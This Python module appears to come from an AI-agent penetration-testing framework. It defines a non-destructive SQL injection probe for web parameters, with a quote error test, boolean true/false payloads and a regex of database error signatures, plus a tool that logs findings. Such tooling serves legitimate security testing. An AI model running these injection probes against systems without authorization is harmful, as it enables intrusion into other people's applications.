"""Offensive web tools (§9, §10, §12).

Phase 4 ships the injection specialist's core: ``test_sqli`` (the canonical
depth tool) and ``record_finding`` (the meta tool every specialist uses to
write a confirmed vulnerability to the blackboard).

Non-destructive default posture (§12): ``test_sqli`` confirms injection with
**benign reads** — an error probe and a boolean true/false pair — never a
mutating payload. It returns evidence text; the specialist decides whether to
``record_finding``. That keeps the LLM the adaptive planner, not a fixed rule.
"""

from __future__ import annotations

import difflib
import re

from pentai.blackboard.schema import Finding
from pentai.tools.http import inject_param
from pentai.tools.registry import spec

# Signatures of database errors leaking into the response body (error-based SQLi).
_SQL_ERROR_SIGNATURES = re.compile(
    r"(SQL syntax|mysql_fetch|mysqli?_|ORA-\d{5}|PostgreSQL.*ERROR|"
    r"SQLite/JDBCDriver|SQLiteException|Unclosed quotation mark|"
    r"quoted string not properly terminated|Microsoft OLE DB Provider|"
    r"ODBC SQL Server Driver|Warning.*\Wpg_|valid MySQL result|"
    r"You have an error in your SQL syntax)",
    re.IGNORECASE,
)

_ERROR_PAYLOAD = "'"
_TRUE_PAYLOAD = "' AND '1'='1"
_FALSE_PAYLOAD = "' AND '1'='2"


def _send(ctx, url, method, param, value, data):
    """One probe: inject ``value`` into ``param`` (query for GET, body for POST)."""
    return inject_param(ctx, url, method, param, value, data, follow_redirects=False)


def _similarity(a: str, b: str) -> float:
    return difflib.SequenceMatcher(None, a, b).ratio()


def test_sqli(ctx, url: str, param: str, method: str = "GET",
              data: dict | None = None, base_value: str = "1") -> str:
    """Probe ``param`` for SQL injection (error-based + boolean-blind), non-destructively."""
    method = method.upper()
    baseline = _send(ctx, url, method, param, base_value, data)
    base_body = baseline.text or ""

    # 1) Error-based: a lone quote that surfaces a DB error.
    error_resp = _send(ctx, url, method, param, base_value + _ERROR_PAYLOAD, data)
    error_match = _SQL_ERROR_SIGNATURES.search(error_resp.text or "")
    if error_match:
        return (
            f"SQLi CONFIRMED (error-based) on {param} [{method}] at {url}\n"
            f"payload: {base_value + _ERROR_PAYLOAD!r}\n"
            f"DB error leaked: {error_match.group(0)!r}\n"
            f"This is non-destructive proof; record_finding with confirmed=true."
        )

    # 2) Boolean-blind: TRUE resembles baseline, FALSE diverges.
    true_resp = _send(ctx, url, method, param, base_value + _TRUE_PAYLOAD, data)
    false_resp = _send(ctx, url, method, param, base_value + _FALSE_PAYLOAD, data)
    true_sim = _similarity(base_body, true_resp.text or "")
    false_sim = _similarity(base_body, false_resp.text or "")

    if true_sim > 0.95 and (true_sim - false_sim) > 0.1:
        return (
            f"SQLi CONFIRMED (boolean-blind) on {param} [{method}] at {url}\n"
            f"TRUE payload {base_value + _TRUE_PAYLOAD!r} → response similarity {true_sim:.2f} to baseline\n"
            f"FALSE payload {base_value + _FALSE_PAYLOAD!r} → similarity {false_sim:.2f}\n"
            f"The TRUE/FALSE divergence indicates the parameter alters the query. "
            f"record_finding with confirmed=true."
        )

    return (
        f"No SQLi detected on {param} [{method}] at {url}. "
        f"error-probe: no DB error; boolean true/false similarity {true_sim:.2f}/{false_sim:.2f}. "
        f"Consider a different parameter, the form action URL, or run_python for a custom probe."
    )


def record_finding(ctx, title: str, vuln_class: str, affected_url: str,
                   parameter: str = "", severity: str = "info", evidence: str = "",
                   description: str = "", reproduction: str = "", http_method: str = "",
                   confirmed: bool = False, remediation: str = "") -> str:
    """Write a confirmed/suspected vulnerability to the blackboard findings store."""
    finding = ctx.blackboard.record_finding(Finding(
        title=title, vuln_class=vuln_class, severity=severity, affected_url=affected_url,
        parameter=parameter, http_method=http_method, description=description,
        evidence=evidence, reproduction=reproduction, confirmed=confirmed,
        remediation=remediation, agent=ctx.agent,
    ))
    state = "confirmed" if finding.confirmed else "suspected"
    return (f"Recorded {state} {finding.severity} finding [{finding.id}] '{finding.title}' "
            f"({finding.vuln_class}) on {finding.affected_url}"
            + (f" param={finding.parameter}" if finding.parameter else ""))


TEST_SQLI = spec(
    "test_sqli",
    "Non-destructively probe one parameter for SQL injection (error-based and "
    "boolean-blind, GET or POST). Returns evidence; does not record the finding.",
    {"url": {"type": "string"}, "param": {"type": "string"},
     "method": {"type": "string", "default": "GET"},
     "data": {"type": "object", "description": "other form fields for POST/GET"},
     "base_value": {"type": "string", "default": "1"}},
    ["url", "param"], test_sqli, target_arg="url",
)

RECORD_FINDING = spec(
    "record_finding",
    "Write a confirmed or suspected vulnerability to the shared findings store. "
    "Set confirmed=true only with concrete evidence.",
    {"title": {"type": "string"}, "vuln_class": {"type": "string"},
     "affected_url": {"type": "string"},
     "severity": {"type": "string", "enum": ["info", "low", "medium", "high", "critical"]},
     "parameter": {"type": "string"}, "http_method": {"type": "string"},
     "evidence": {"type": "string"}, "description": {"type": "string"},
     "reproduction": {"type": "string"}, "confirmed": {"type": "boolean"},
     "remediation": {"type": "string"}},
    ["title", "vuln_class", "affected_url"], record_finding,
)
